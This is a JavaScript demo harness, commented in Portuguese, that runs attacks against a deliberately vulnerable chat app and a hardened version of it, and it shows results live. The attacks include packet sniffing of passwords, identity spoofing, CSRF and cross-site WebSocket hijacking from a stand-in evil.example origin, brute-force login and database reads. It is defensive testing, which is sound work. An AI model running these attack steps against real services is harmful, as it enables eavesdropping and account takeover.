// Os ataques da demonstração, um por vez, contra o ORIGINAL e a FINAL. A
// lógica espelha attacks/matrix.js (a matriz oficial, que não é alterada),
// mas cada passo é EMITIDO na hora (requisição, resposta, comando, saída)
// para o painel mostrar ao vivo. Os usuários de ataque são criados uma vez e
// reaproveitados: o login/registro da final tem limite de 20 por IP a cada
// 15 min, e o próprio apresentador também precisa logar no chat.
import { io } from "socket.io-client";
import { WebSocket } from "ws";
import { readFileSync, mkdirSync } from "node:fs";
import { randomBytes } from "node:crypto";
import path from "node:path";
import { request, asJson, Jar } from "../lib/net.js";
import { ALVOS, ROOT, run, temComando, psqlFinal, psqlOriginal } from "./infra.js";

const MT = 5000;
const EVIL = "https://evil.example";
const CAPTURAS = path.join(ROOT, "evidencias/painel");
const corta = (s, n = 900) => (s.length > n ? `${s.slice(0, n)}… (+${s.length - n} caracteres)` : s);
const marcador = (p) => `${p}-${randomBytes(4).toString("hex")}`;
const espera = (ms) => new Promise((r) => setTimeout(r, ms));

// --- Registro dos passos ----------------------------------------------------
const CAB_REQ = ["origin", "cookie", "content-type"];
const CAB_RES = ["set-cookie", "strict-transport-security", "content-security-policy", "ratelimit-remaining", "ratelimit-limit", "content-type", "location"];
const encurtaCookie = (v) => String(v).replace(/=([^;\s]{18})[^;\s]+/g, "=$1…");

function escolhe(headers, nomes, todos) {
  const out = {};
  for (const [k, v] of Object.entries(headers ?? {})) {
    if (todos || nomes.includes(k.toLowerCase())) out[k] = Array.isArray(v) ? v.join("\n") : String(v);
  }
  return out;
}

// `emit` manda um evento ao navegador; o tracer amarra o alvo em cada passo.
export function tracer(emit, alvo) {
  return {
    log: (texto) => emit({ t: "log", alvo, texto }),
    info: (titulo, linhas, destaque = []) => emit({ t: "passo", alvo, tipo: "info", titulo, linhas, destaque }),
    cmd: (titulo, comando, saida, destaque = []) => emit({ t: "passo", alvo, tipo: "cmd", titulo, comando, saida: corta(saida.trim() || "(sem saída)", 1600), destaque }),
    async http(titulo, metodo, url, opts = {}, { destaque = [], todosCabecalhos = false } = {}) {
      const cab = { ...(opts.headers ?? {}) };
      if (opts.body !== undefined) cab["Content-Type"] = "application/json";
      if (opts.jar?.header()) cab.Cookie = encurtaCookie(opts.jar.header());
      const res = await request(metodo, url, { timeoutMs: MT, ...opts });
      emit({
        t: "passo", alvo, tipo: "http", titulo, destaque,
        req: { metodo, url, cabecalhos: escolhe(cab, CAB_REQ), corpo: opts.body === undefined ? "" : JSON.stringify(opts.body) },
        res: {
          status: res.status,
          erro: res.error ?? null,
          cabecalhos: escolhe(res.headers, CAB_RES, todosCabecalhos),
          corpo: corta(res.body ?? ""),
        },
      });
      return res;
    },
  };
}

// --- Usuários de ataque (criados uma vez, reaproveitados) -------------------
const cache = { original: null, final: null };
export const esquecerUsuarios = () => { cache.original = null; cache.final = null; };

async function prepOriginal(tag) {
  const api = ALVOS.original.api;
  const email = `atk-painel-${tag}-${Date.now()}@example.invalid`;
  const password = "senha-de-ataque";
  // O /register do original nunca responde (bug dele): dispara e espera o
  // usuário aparecer.
  await request("POST", `${api}/register`, { body: { email, password, name: `atacante-${tag}` }, timeoutMs: 2000 });
  let id = null;
  for (let i = 0; i < 20 && id === null; i += 1) {
    const rows = asJson(await request("POST", `${api}/checkUserExists`, { body: { email }, timeoutMs: 2000 })) ?? [];
    if (rows.length >= 1) id = rows[rows.length - 1].id;
    else await espera(200);
  }
  const jar = new Jar();
  await request("POST", `${api}/login`, { body: { email, password }, jar, timeoutMs: 3000 });
  return { email, password, id, jar };
}

async function prepFinal(tag) {
  const { api, origin, caPath } = ALVOS.final;
  const email = `atk-painel-${tag}-${Date.now()}@example.invalid`;
  const password = "senha-de-ataque-1234";
  const headers = { Origin: origin };
  await request("POST", `${api}/register`, { headers, body: { email, password, name: `atacante-${tag}` }, caPath, timeoutMs: MT });
  const jar = new Jar();
  const login = await request("POST", `${api}/login`, { headers, body: { email, password }, jar, caPath, timeoutMs: MT });
  if (login.status !== 200) throw new Error(`login do usuário de ataque na final respondeu ${login.status} (limite de tentativas? use "Zerar limite")`);
  return { email, password, id: asJson(login)?.id ?? null, jar };
}

export async function usuariosOriginal(log) {
  const c = cache.original;
  if (c?.a.id && c?.b.id) return c;
  log("criando os usuários de ataque no original…");
  cache.original = { a: await prepOriginal("a"), b: await prepOriginal("b") };
  if (!cache.original.a.id) { cache.original = null; throw new Error("não consegui criar o usuário de ataque no original (ele está no ar?)"); }
  return cache.original;
}

export async function usuariosFinal(log) {
  const { api, caPath } = ALVOS.final;
  const c = cache.final;
  if (c) {
    // Sessões ficam no Postgres: valem mesmo depois de recriar o backend.
    const me = await request("GET", `${api}/me`, { jar: c.a.jar, caPath, timeoutMs: MT });
    const me2 = await request("GET", `${api}/me`, { jar: c.b.jar, caPath, timeoutMs: MT });
    if (me.status === 200 && me2.status === 200) return c;
  }
  log("criando os usuários de ataque no Secure Chat…");
  cache.final = { a: await prepFinal("a"), b: await prepFinal("b") };
  return cache.final;
}

// --- Auxiliares de WebSocket ------------------------------------------------
// Original: um ouvinte socket.io SEM login espera um broadcast enviado por
// outro cliente.
const ouvinteSocketIo = (origin) =>
  new Promise((resolve) => {
    const api = ALVOS.original.api;
    const base = { transports: ["websocket"], reconnection: false, timeout: 3000, forceNew: true };
    const ouvinte = io(api, origin ? { ...base, extraHeaders: { Origin: origin } } : base);
    const remetente = io(api, base);
    const marca = marcador("MENSAGEM-PRIVADA");
    let conectou = false;
    let fim = false;
    const termina = (v) => { if (!fim) { fim = true; try { ouvinte.close(); remetente.close(); } catch {} resolve({ conectou, marca, ...v }); } };
    const timer = setTimeout(() => termina({ recebido: false, motivo: "nada chegou em 6 s" }), 6000);
    ouvinte.on("receive_message", (d) => { clearTimeout(timer); termina({ recebido: true, dados: d }); });
    ouvinte.on("connect_error", (e) => { clearTimeout(timer); termina({ recebido: false, motivo: `conexão recusada: ${e.message}` }); });
    ouvinte.on("connect", () => {
      conectou = true;
      remetente.on("connect", () => setTimeout(() => remetente.emit("send_message", { message: marca, room: { id: 1 } }), 150));
    });
  });

// Final: tenta o upgrade do /ws e diz se abriu (101) ou o status da recusa.
const upgradeWs = ({ cookie, origin }) =>
  new Promise((resolve) => {
    const { ws: url, caPath } = ALVOS.final;
    const headers = cookie ? { Cookie: cookie } : {};
    const sock = new WebSocket(url, { headers, origin, ca: readFileSync(caPath), rejectUnauthorized: true });
    let fim = false;
    const termina = (v) => { if (!fim) { fim = true; try { sock.terminate(); } catch {} resolve(v); } };
    const timer = setTimeout(() => termina({ aberto: false, status: 0, motivo: "timeout" }), 6000);
    sock.on("open", () => { clearTimeout(timer); termina({ aberto: true, status: 101 }); });
    sock.on("unexpected-response", (_q, res) => { clearTimeout(timer); termina({ aberto: false, status: res.statusCode }); });
    sock.on("error", (e) => { clearTimeout(timer); termina({ aberto: false, status: 0, motivo: e.message }); });
  });

const passoWs = (t, titulo, { origin, cookie }, r) =>
  t.info(titulo, [
    `GET ${ALVOS.final.ws}  (pedido de upgrade para WebSocket)`,
    `Origin: ${origin ?? "(nenhum)"}`,
    `Cookie: ${cookie ? encurtaCookie(cookie) : "(nenhum: sem login)"}`,
    r.aberto ? "→ 101 Switching Protocols: CONEXÃO ABERTA" : `→ ${r.status || "erro"} ${r.status === 401 ? "Unauthorized" : r.status === 403 ? "Forbidden" : r.motivo ?? ""}: conexão RECUSADA`,
  ], r.aberto ? ["CONEXÃO ABERTA"] : ["RECUSADA"]);

// --- Escuta de rede: captura com dumpcap e leitura com tshark ---------------
async function captura(t, filtro, segundos, arquivo, gerarTrafego) {
  if (!(await temComando("dumpcap")) || !(await temComando("tshark"))) {
    t.info("Ferramenta ausente", ["dumpcap/tshark não instalados.", "Instale com: sudo apt install tshark  (e entre no grupo wireshark)"]);
    return null;
  }
  const lista = await run("dumpcap", ["-D"], { timeoutMs: 5000 });
  const iface = /\blo\b/.test(lista.stdout) ? "lo" : /\bany\b/.test(lista.stdout) ? "any" : null;
  if (!iface) {
    t.info("Sem permissão de captura", ["dumpcap não enxerga a interface de loopback nesta sessão.", "Entre no grupo wireshark e abra um terminal novo."]);
    return null;
  }
  mkdirSync(CAPTURAS, { recursive: true });
  t.log(`capturando pacotes em "${iface}" (${filtro}) por ${segundos} s…`);
  const cap = run("dumpcap", ["-q", "-i", iface, "-f", filtro, "-a", `duration:${segundos}`, "-w", arquivo], { timeoutMs: (segundos + 10) * 1000 });
  await espera(1500);
  await gerarTrafego();
  const r = await cap;
  if (r.code !== 0) { t.info("A captura falhou", [r.stderr.trim() || `dumpcap saiu com ${r.code}`]); return null; }
  return arquivo;
}

// find-plaintext.js: o mesmo detector da matriz (claro, hex e base64).
const achaNaCaptura = async (arquivo, marca) =>
  (await run("node", ["scripts/lib/find-plaintext.js", marca], { input: readFileSync(arquivo), timeoutMs: 15_000 })).code;

// =========================== CATÁLOGO =======================================
// Cada ataque: id, título, o que o atacante tenta, o que falar, e uma função
// por alvo que devolve { vulneravel: true|false|null, explicacao }.
export const ATAQUES = [
  {
    id: "1",
    titulo: "Escuta de rede (sniffing)",
    tenta: "Quem está na mesma rede (Wi-Fi público, roteador comprometido) captura os pacotes e lê o que passa por eles.",
    fala: "No original tudo trafega em HTTP puro: a senha e a mensagem aparecem escritas na captura. No nosso, o TLS cifra na borda: o atacante só vê bytes embaralhados.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const senha = marcador("SENHA-DA-VITIMA");
      const msg = marcador("MENSAGEM-SECRETA");
      const arquivo = path.join(CAPTURAS, "sniff-original.pcapng");
      const ok = await captura(t, "tcp port 18000", 7, arquivo, async () => {
        await t.http("A vítima faz login (senha digitada)", "POST", `${ALVOS.original.api}/login`, { body: { email: a.email, password: senha }, timeoutMs: 1500 }, { destaque: [senha] });
        const sala = asJson(await request("POST", `${ALVOS.original.api}/createRoom`, { body: { name: "sala-sniff" }, jar: a.jar, timeoutMs: MT }));
        const roomId = Array.isArray(sala) ? sala[0]?.id : sala?.id;
        await t.http("A vítima manda uma mensagem", "POST", `${ALVOS.original.api}/messages`, { body: { room: { id: roomId }, user: { id: a.id }, message: msg }, timeoutMs: MT }, { destaque: [msg] });
      });
      if (!ok) return { vulneravel: null, explicacao: "sem captura de pacotes nesta máquina" };
      const vis = await run("tshark", ["-r", arquivo, "-d", "tcp.port==18000,http", "-Y", "http.request", "-T", "fields", "-e", "http.request.method", "-e", "http.request.uri", "-e", "http.file_data"], { timeoutMs: 20_000 });
      // Versões novas do tshark imprimem o corpo (http.file_data) em hex:
      // decodifica para o texto que o atacante de fato lê.
      const legivel = vis.stdout.split("\n").map((l) => l.split("\t").map((c) =>
        (/^(?:[0-9a-f]{2})+$/i.test(c) ? Buffer.from(c, "hex").toString("utf8") : c)).join("  ")).join("\n");
      t.cmd("O que o atacante lê na captura", `tshark -r sniff-original.pcapng -Y http.request`, legivel, [senha, msg]);
      const [rs, rm] = [await achaNaCaptura(arquivo, senha), await achaNaCaptura(arquivo, msg)];
      if (rs === 0 && rm === 0) return { vulneravel: true, explicacao: "a senha e a mensagem aparecem em texto claro nos pacotes" };
      return { vulneravel: null, explicacao: `marcadores não encontrados na captura (senha=${rs}, mensagem=${rm})` };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const senha = marcador("SENHA-DA-VITIMA");
      const arquivo = path.join(CAPTURAS, "sniff-final.pcapng");
      let status = 0;
      const ok = await captura(t, "tcp port 443", 7, arquivo, async () => {
        const r = await t.http("A vítima faz login (senha digitada)", "POST", `${api}/login`, { headers: { Origin: origin }, body: { email: a.email, password: senha }, caPath }, { destaque: [senha] });
        status = r.status;
      });
      if (!ok) return { vulneravel: null, explicacao: "sem captura de pacotes nesta máquina" };
      const pacotes = (await run("tshark", ["-r", arquivo], { timeoutMs: 20_000 })).stdout.trim().split("\n").filter(Boolean).length;
      const dados = await run("tshark", ["-r", arquivo, "-Y", "tls.app_data", "-T", "fields", "-e", "tls.app_data"], { timeoutMs: 20_000 });
      const amostra = dados.stdout.split("\n").filter(Boolean).slice(0, 4).map((l) => l.slice(0, 120)).join("\n");
      t.cmd("O que o atacante lê na captura (dados da aplicação)", "tshark -r sniff-final.pcapng -Y tls.app_data", amostra || "(nenhum dado de aplicação)");
      const rc = await achaNaCaptura(arquivo, senha);
      t.info("Procura da senha nos bytes capturados", [`pacotes capturados: ${pacotes}`, `login chegou ao servidor: status ${status}`, rc === 10 ? "senha: NÃO ENCONTRADA (nem em claro, nem em hex, nem em base64)" : `senha: resultado ${rc}`], ["NÃO ENCONTRADA"]);
      if (![200, 401, 429].includes(status)) return { vulneravel: null, explicacao: "o login não chegou ao servidor dentro da captura; a ausência não prova nada" };
      if (rc === 0) return { vulneravel: true, explicacao: "a senha apareceu na captura (NÃO esperado)" };
      if (rc === 10 && pacotes > 0) return { vulneravel: false, explicacao: `a senha trafegou e não aparece em nenhum dos ${pacotes} pacotes: o TLS cifra tudo` };
      return { vulneravel: null, explicacao: "captura vazia ou detector falhou" };
    },
  },
  {
    id: "2",
    titulo: "Falsificar identidade",
    tenta: "Virar outro usuário sem saber a senha dele.",
    fala: "No original, a rota /session aceita qualquer userId: basta dizer 'eu sou o 424242'. No nosso, essas rotas não existem e quem envia é sempre o dono da sessão no servidor.",
    async original(t) {
      const jar = new Jar();
      await t.http("Atacante diz ao servidor quem ele é", "POST", `${ALVOS.original.api}/session`, { body: { userId: 424242 }, jar }, { destaque: ["424242"] });
      const r = await t.http("Servidor confirma a identidade falsa", "GET", `${ALVOS.original.api}/session`, { jar }, { destaque: ["424242"] });
      const vuln = asJson(r)?.id === 424242;
      return { vulneravel: vuln, explicacao: vuln ? "o servidor aceitou que o atacante é o usuário 424242" : "o servidor não refletiu a identidade falsa" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const s1 = await t.http("Atacante tenta definir o próprio userId", "POST", `${api}/session`, { headers: { Origin: origin }, body: { userId: 1 }, jar: a.jar, caPath });
      const s2 = await t.http("Atacante tenta ler a sessão", "GET", `${api}/session`, { jar: a.jar, caPath });
      const s3 = await t.http("Atacante tenta mandar mensagem como outro usuário", "POST", `${api}/messages`, { headers: { Origin: origin }, body: { room: { id: 1 }, user: { id: 1 }, message: "x" }, jar: a.jar, caPath });
      const bloq = [s1.status, s2.status, s3.status].every((s) => s === 404 || s === 401);
      return { vulneravel: !bloq, explicacao: bloq ? "as rotas de falsificação não existem (404); o remetente vem da sessão do servidor" : "alguma rota de falsificação respondeu" };
    },
  },
  {
    id: "3",
    titulo: "Ler sala alheia",
    tenta: "Ler as mensagens de uma sala sem ser membro, e até sem login.",
    fala: "No original, qualquer um lê qualquer sala só trocando o número na URL. No nosso, o servidor confere se você é membro: quem é de fora recebe 403, e o dono lê normalmente.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const api = ALVOS.original.api;
      const sala = asJson(await t.http("A vítima cria uma sala privada", "POST", `${api}/createRoom`, { body: { name: "sala-da-vitima" }, jar: a.jar }));
      const roomId = Array.isArray(sala) ? sala[0]?.id : sala?.id;
      const segredo = marcador("SEGREDO");
      await t.http("A vítima escreve na sala", "POST", `${api}/messages`, { body: { room: { id: roomId }, user: { id: a.id }, message: segredo } }, { destaque: [segredo] });
      const r = await t.http("Atacante SEM LOGIN lê a sala", "GET", `${api}/messages/${roomId}`, {}, { destaque: [segredo] });
      const vuln = (asJson(r) ?? []).some?.((m) => String(m.message).includes(segredo)) ?? false;
      return { vulneravel: vuln, explicacao: vuln ? "um anônimo leu a mensagem privada" : "a mensagem não foi lida" };
    },
    async final(t) {
      const { a, b } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const sala = asJson(await t.http("A vítima cria uma sala", "POST", `${api}/createRoom`, { headers: { Origin: origin }, body: {}, jar: b.jar, caPath }));
      const roomId = sala?.id;
      const m = await t.http("Atacante (logado, mas de fora) tenta ler as mensagens", "GET", `${api}/messages/${roomId}`, { jar: a.jar, caPath });
      const u = await t.http("Atacante tenta listar os membros", "GET", `${api}/roomUsers/${roomId}`, { jar: a.jar, caPath });
      const dono = await t.http("Controle: a dona da sala lê normalmente", "GET", `${api}/messages/${roomId}`, { jar: b.jar, caPath });
      if (dono.status !== 200) return { vulneravel: null, explicacao: `o controle falhou (a dona recebeu ${dono.status})` };
      const bloq = m.status === 403 && u.status === 403;
      return { vulneravel: !bloq, explicacao: bloq ? "quem não é membro recebe 403; a dona lê (200)" : "um não-membro conseguiu ler" };
    },
  },
  {
    id: "4",
    titulo: "Ouvinte anônimo no tempo real",
    tenta: "Conectar no canal de tempo real sem login e escutar as mensagens de todo mundo.",
    fala: "No original, o socket aceita qualquer um e entrega todas as mensagens. No nosso, o WebSocket só abre com sessão válida: sem login, 401.",
    async original(t) {
      const r = await ouvinteSocketIo();
      t.info("Atacante conecta no socket.io SEM login", [
        `io("${ALVOS.original.api}")   (sem cookie, sem senha)`,
        `conectou: ${r.conectou ? "SIM" : "não"}`,
        "outro usuário envia uma mensagem…",
        r.recebido ? `o atacante RECEBEU: ${JSON.stringify(r.dados)}` : `nada recebido (${r.motivo})`,
      ], [r.marca, "RECEBEU"]);
      return { vulneravel: r.recebido, explicacao: r.recebido ? "um ouvinte anônimo recebeu a mensagem de outra pessoa" : "o ouvinte não recebeu nada" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { origin } = ALVOS.final;
      const anon = await upgradeWs({ origin });
      passoWs(t, "Atacante tenta abrir o WebSocket SEM login", { origin }, anon);
      const auth = await upgradeWs({ origin, cookie: a.jar.header() });
      passoWs(t, "Controle: com login, abre", { origin, cookie: a.jar.header() }, auth);
      if (anon.aberto) return { vulneravel: true, explicacao: "o WebSocket abriu sem login" };
      if (!auth.aberto) return { vulneravel: null, explicacao: "o controle falhou: nem com login abriu" };
      return { vulneravel: false, explicacao: `sem login: recusado (${anon.status}); com login: abre` };
    },
  },
  {
    id: "5",
    titulo: "Vazamento do hash de senha",
    tenta: "Obter o hash da senha de alguém para tentar quebrá-lo offline.",
    fala: "No original, uma rota pública devolve o usuário inteiro, inclusive o hash bcrypt da senha. No nosso, essa rota foi removida.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const r = await request("POST", `${ALVOS.original.api}/checkUserExists`, { body: { email: a.email }, timeoutMs: MT });
      const hash = (asJson(r) ?? []).find?.((u) => /^\$2[aby]\$/.test(u.password || ""))?.password;
      await t.http("Atacante pergunta se o e-mail existe", "POST", `${ALVOS.original.api}/checkUserExists`, { body: { email: a.email } }, { destaque: hash ? [hash] : [] });
      return { vulneravel: Boolean(hash), explicacao: hash ? "a resposta traz o hash bcrypt da senha" : "nenhum hash na resposta" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const r = await t.http("Atacante tenta a mesma rota", "POST", `${api}/checkUserExists`, { headers: { Origin: origin }, body: { email: a.email }, jar: a.jar, caPath });
      return { vulneravel: r.status !== 404, explicacao: r.status === 404 ? "a rota não existe mais (404)" : `respondeu ${r.status}` };
    },
  },
  {
    id: "6",
    titulo: "Entrar em sala sem convite",
    tenta: "Entrar numa sala privada sabendo só o número dela.",
    fala: "No original, basta o número da sala para entrar. No nosso, é preciso o convite secreto: com o convite errado, 403; com o certo, entra.",
    async original(t) {
      const { a, b } = await usuariosOriginal(t.log);
      const api = ALVOS.original.api;
      const sala = asJson(await t.http("A vítima cria uma sala privada", "POST", `${api}/createRoom`, { body: { name: "sala-privada" }, jar: a.jar }));
      const roomId = Array.isArray(sala) ? sala[0]?.id : sala?.id;
      const r = await t.http("Atacante entra só com o número da sala", "POST", `${api}/joinRooms`, { body: { idRoom: roomId }, jar: b.jar });
      const vuln = r.status === 200 && (asJson(r) ?? []).length >= 1;
      return { vulneravel: vuln, explicacao: vuln ? "o atacante virou membro sem convite" : `respondeu ${r.status}` };
    },
    async final(t) {
      const { a, b } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const sala = asJson(await request("POST", `${api}/createRoom`, { headers: { Origin: origin }, body: {}, jar: b.jar, caPath, timeoutMs: MT }));
      t.info("A vítima cria uma sala", [`sala #${sala?.id} criada; o convite secreto fica só com a vítima`]);
      const errado = await t.http("Atacante tenta entrar com um convite chutado", "POST", `${api}/joinRooms`, { headers: { Origin: origin }, body: { idRoom: sala?.id, key: "chave-errada" }, jar: a.jar, caPath });
      const certo = await t.http("Controle: com o convite certo, entra", "POST", `${api}/joinRooms`, { headers: { Origin: origin }, body: { idRoom: sala?.id, key: sala?.key }, jar: a.jar, caPath });
      if (errado.status === 200) return { vulneravel: true, explicacao: "entrou com o convite errado" };
      if (certo.status !== 200) return { vulneravel: null, explicacao: `o controle falhou (convite certo: ${certo.status})` };
      return { vulneravel: false, explicacao: `convite errado: ${errado.status}; convite certo: 200` };
    },
  },
  {
    id: "7",
    titulo: "Ler o banco de dados",
    tenta: "Quem tem acesso ao banco (backup vazado, administrador curioso, invasão do servidor) lê as conversas.",
    fala: "No original, as mensagens ficam em texto puro no banco. No nosso, o banco só guarda envelopes cifrados, e recusa texto puro até de quem tem acesso direto a ele.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const api = ALVOS.original.api;
      const sala = asJson(await request("POST", `${api}/createRoom`, { body: { name: "sala-db" }, jar: a.jar, timeoutMs: MT }));
      const roomId = Array.isArray(sala) ? sala[0]?.id : sala?.id;
      const segredo = marcador("SEGREDO");
      await t.http("A vítima escreve uma mensagem", "POST", `${api}/messages`, { body: { room: { id: roomId }, user: { id: a.id }, message: segredo } }, { destaque: [segredo] });
      const sql = "SELECT id, message FROM messages ORDER BY id DESC LIMIT 3";
      const r = await psqlOriginal(sql);
      t.cmd("Atacante abre o banco", `psql -c "${sql}"`, r.stdout || r.stderr, [segredo]);
      const vuln = r.stdout.includes(segredo);
      return { vulneravel: r.code === 0 ? vuln : null, explicacao: vuln ? "a mensagem está legível no banco" : "não consegui ler o banco do original" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const sql = "SELECT id, left(message, 110) AS envelope FROM messages ORDER BY id DESC LIMIT 3";
      const r = await psqlFinal(sql);
      t.cmd("Atacante abre o banco (as mensagens reais do chat)", `psql -c "${sql}"`, r.stdout || "(nenhuma mensagem ainda: converse no chat antes da demonstração)", ['"ct":']);
      // Prova mais forte: mesmo com acesso direto, o banco recusa gravar texto puro.
      const sala = asJson(await request("POST", `${api}/createRoom`, { headers: { Origin: origin }, body: {}, jar: a.jar, caPath, timeoutMs: MT }));
      const roomId = Number(sala?.id);
      const userId = Number(a.id);
      if (!Number.isInteger(roomId) || !Number.isInteger(userId)) return { vulneravel: null, explicacao: "não consegui preparar a sala de teste" };
      const ins = `BEGIN;\nINSERT INTO messages (room, user_id, message, key_version, cid)\n  VALUES (${roomId}, ${userId}, 'SEGREDO em texto puro', 1, 'painel-${Date.now()}');\nROLLBACK;`;
      const w = await psqlFinal(ins);
      t.cmd("Atacante tenta gravar texto puro direto no banco", ins, `${w.stdout}${w.stderr}`, ["violates check constraint", "viola a restrição de verificação"]);
      if (w.code === 0) return { vulneravel: true, explicacao: "o banco aceitou texto puro" };
      if (/check constraint|restrição de verificação/i.test(w.stderr)) return { vulneravel: false, explicacao: "o banco só guarda envelopes cifrados e recusa texto puro (CHECK)" };
      return { vulneravel: null, explicacao: "erro inesperado ao testar o banco" };
    },
  },
  {
    id: "8a",
    titulo: "CSRF (site malicioso age por você)",
    tenta: "A vítima, logada, abre um site malicioso; o site faz pedidos ao chat em nome dela (o navegador anexa o cookie).",
    fala: "No original, o pedido vindo de outro site é aceito e a ação acontece com a conta da vítima. No nosso, o servidor confere a origem: de outro site, 403.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const r = await t.http("evil.example cria uma sala com o cookie da vítima", "POST", `${ALVOS.original.api}/createRoom`, { headers: { Origin: EVIL }, body: { name: "criada-pelo-atacante" }, jar: a.jar }, { destaque: [EVIL, "criada-pelo-atacante"] });
      const vuln = r.status === 200;
      return { vulneravel: vuln, explicacao: vuln ? "a ação de outro site foi executada na conta da vítima" : `respondeu ${r.status}` };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const r = await t.http("evil.example tenta criar uma sala com o cookie da vítima", "POST", `${api}/createRoom`, { headers: { Origin: EVIL }, body: {}, jar: a.jar, caPath }, { destaque: [EVIL] });
      const ok = await t.http("Controle: do próprio site, funciona", "POST", `${api}/createRoom`, { headers: { Origin: origin }, body: {}, jar: a.jar, caPath });
      if (r.status < 400) return { vulneravel: true, explicacao: "o pedido de outro site foi aceito" };
      if (ok.status < 200 || ok.status > 299) return { vulneravel: null, explicacao: `o controle falhou (${ok.status})` };
      return { vulneravel: false, explicacao: `de outro site: ${r.status}; do próprio site: ${ok.status} (sala criada)` };
    },
  },
  {
    id: "8b",
    titulo: "CSWSH (site malicioso abre o tempo real)",
    tenta: "O mesmo truque do CSRF, mas abrindo o canal de tempo real em nome da vítima para ler as mensagens dela.",
    fala: "No original, o resultado varia: o CORS do socket.io às vezes barra a origem estranha, mas o canal continua aberto para anônimos (ataque 4). No nosso, o WebSocket confere a origem antes de tudo: 403 mesmo com o cookie da vítima.",
    async original(t) {
      const r = await ouvinteSocketIo(EVIL);
      t.info("evil.example conecta no socket.io", [
        `io("${ALVOS.original.api}", { Origin: "${EVIL}" })`,
        `conectou: ${r.conectou ? "SIM" : "não"}`,
        r.recebido ? `RECEBEU a mensagem de outra pessoa: ${JSON.stringify(r.dados)}` : `nada recebido (${r.motivo})`,
      ], [EVIL, r.marca, "RECEBEU"]);
      return { vulneravel: r.recebido, explicacao: r.recebido ? "a conexão de outro site recebeu as mensagens" : "o CORS do socket.io barrou desta vez (o canal anônimo do ataque 4 continua aberto)" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { origin } = ALVOS.final;
      const cookie = a.jar.header();
      const r = await upgradeWs({ cookie, origin: EVIL });
      passoWs(t, "evil.example abre o WebSocket com o cookie da vítima", { origin: EVIL, cookie }, r);
      const c = await upgradeWs({ cookie, origin });
      passoWs(t, "Controle: do próprio site, abre", { origin, cookie }, c);
      if (r.aberto) return { vulneravel: true, explicacao: "abriu a partir de outro site" };
      if (!c.aberto) return { vulneravel: null, explicacao: "o controle falhou" };
      return { vulneravel: false, explicacao: `de outro site: ${r.status}; do próprio site: abre` };
    },
  },
  {
    id: "9",
    titulo: "Força bruta de login",
    tenta: "Tentar senhas em sequência até acertar.",
    fala: "No original, dá para tentar sem limite. No nosso, depois de poucas tentativas o servidor responde 429 e bloqueia por 15 minutos.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const tent = await Promise.all(Array.from({ length: 30 }, (_, i) =>
        request("POST", `${ALVOS.original.api}/login`, { body: { email: a.email, password: `chute-${i}` }, timeoutMs: 1500 })));
      const bloqueadas = tent.filter((r) => r.status === 429).length;
      t.info("Atacante dispara 30 senhas de uma vez", [
        ...tent.slice(0, 6).map((r, i) => `tentativa ${i + 1}: senha "chute-${i}" → ${r.status || r.error}`),
        "…",
        `bloqueadas com 429: ${bloqueadas} de 30`,
        "(o original nem responde a senha errada: a conexão fica pendurada, mas o atacante pode tentar à vontade)",
      ], [`bloqueadas com 429: ${bloqueadas} de 30`]);
      return { vulneravel: bloqueadas === 0, explicacao: bloqueadas === 0 ? "30 tentativas e nenhuma barrada: não há limite" : "houve bloqueio" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const linhas = [];
      let em = 0;
      for (let i = 0; i < 30 && !em; i += 1) {
        const r = await request("POST", `${api}/login`, { headers: { Origin: origin }, body: { email: a.email, password: `chute-${i}` }, caPath, timeoutMs: MT });
        linhas.push(`tentativa ${i + 1}: senha "chute-${i}" → ${r.status}${r.status === 429 ? " Too Many Requests: BLOQUEADO" : ""}`);
        if (r.status === 429) em = i + 1;
      }
      t.info("Atacante tenta senhas em sequência", linhas, ["BLOQUEADO"]);
      return { vulneravel: em === 0, explicacao: em ? `bloqueado com 429 na tentativa ${em}` : "nenhum bloqueio em 30 tentativas" };
    },
    zeraLimiteDepois: true,
  },
  {
    id: "10",
    titulo: "Cookie de sessão roubável",
    tenta: "Roubar o cookie de sessão (por script injetado ou pela rede) para sequestrar a conta.",
    fala: "No original, o cookie vai sem Secure e sem SameSite: pode vazar por HTTP e ir junto em pedidos de outros sites. No nosso: Secure, HttpOnly e SameSite.",
    async original(t) {
      const { a } = await usuariosOriginal(t.log);
      const r = await t.http("Login normal: veja o cookie que o servidor manda", "POST", `${ALVOS.original.api}/login`, { body: { email: a.email, password: a.password }, jar: new Jar() });
      const linha = (r.setCookies ?? []).find((c) => c.startsWith("session=")) ?? "";
      const vuln = Boolean(linha) && (!/;\s*Secure/i.test(linha) || !/;\s*SameSite/i.test(linha));
      return { vulneravel: vuln, explicacao: vuln ? "o cookie não tem Secure nem SameSite" : "flags presentes" };
    },
    async final(t) {
      const { a } = await usuariosFinal(t.log);
      const { api, origin, caPath } = ALVOS.final;
      const r = await t.http("Login normal: veja o cookie que o servidor manda", "POST", `${api}/login`, { headers: { Origin: origin }, body: { email: a.email, password: a.password }, jar: new Jar(), caPath }, { destaque: ["Secure", "HttpOnly", "SameSite=Lax", "SameSite=Strict"] });
      const linha = (r.setCookies ?? []).find((c) => c.startsWith("sid=")) ?? "";
      if (!linha) return { vulneravel: null, explicacao: `login respondeu ${r.status} sem cookie (limite? use "Zerar limite")` };
